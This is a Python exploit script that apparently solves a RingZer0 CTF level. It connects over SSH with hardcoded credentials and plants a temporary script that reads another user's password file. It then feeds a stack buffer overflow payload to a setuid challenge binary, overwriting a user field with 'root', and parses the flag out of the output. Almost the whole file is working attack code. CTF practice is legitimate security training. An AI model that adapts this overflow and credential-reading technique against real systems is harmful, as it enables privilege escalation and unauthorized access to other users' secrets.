#!/usr/bin/env python3
import os
import re
import stat
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
USER = "level2"
PASSWORD = "TJyK9lJwZrgqc8nIIF6o"
NONCE = os.environ.get("VERIFY_NONCE", "manual")


def q(s):
    return "'" + s.replace("'", "'\\''") + "'"


def main():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username=USER, password=PASSWORD, timeout=12)

    script = "/tmp/codex_l2_%d.sh" % int(time.time())
    body = "#!/bin/sh\necho NONCE:%s\ncat /home/level3/.pass\n" % NONCE
    sftp = c.open_sftp()
    with sftp.file(script, "w") as f:
        f.write(body)
    sftp.chmod(
        script,
        stat.S_IRUSR
        | stat.S_IWUSR
        | stat.S_IXUSR
        | stat.S_IRGRP
        | stat.S_IXGRP
        | stat.S_IROTH
        | stat.S_IXOTH,
    )
    sftp.close()

    path = script.encode("latin-1")
    # Overflow command[64] through pass[32] into user[32], changing user to root
    # after initial auth succeeds as nobody/Ksdkjkk32avsh.
    command = path + b"\x00" + b"A" * (96 - len(path) - 1) + b"root\x00"
    payload = b"nobody\nKsdkjkk32avsh\n" + command + b"\n"
    remote_py = (
        "import sys,subprocess,binascii;"
        "p=binascii.unhexlify(sys.argv[1]);"
        "q=subprocess.Popen(['/levels/level2'],stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.PIPE);"
        "o,e=q.communicate(p);"
        "sys.stdout.write(o);sys.stderr.write(e)"
    )
    stdin, stdout, stderr = c.exec_command("/usr/bin/python2 -c %s %s" % (q(remote_py), payload.hex()), timeout=15)
    out = stdout.read().decode("latin-1", "replace")
    err = stderr.read().decode("latin-1", "replace")
    c.exec_command("rm -f %s" % script, timeout=5)[1].channel.recv_exit_status()
    c.close()

    text = out + "\n" + err
    print(text, end="" if text.endswith("\n") else "\n")
    m = re.search(r"FLAG-[A-Za-z0-9_{}()@!#$%^&*+=:;,.?/|~`'\"<>\\\[\]-]+", text)
    if m:
        print("FLAG:%s" % m.group(0))
        return 0
    m = re.search(r"(?m)^([A-Za-z0-9]{20,40})\s*$", text)
    if m and ("NONCE:%s" % NONCE) in text:
        print("PASSWORD:%s" % m.group(1))
        return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
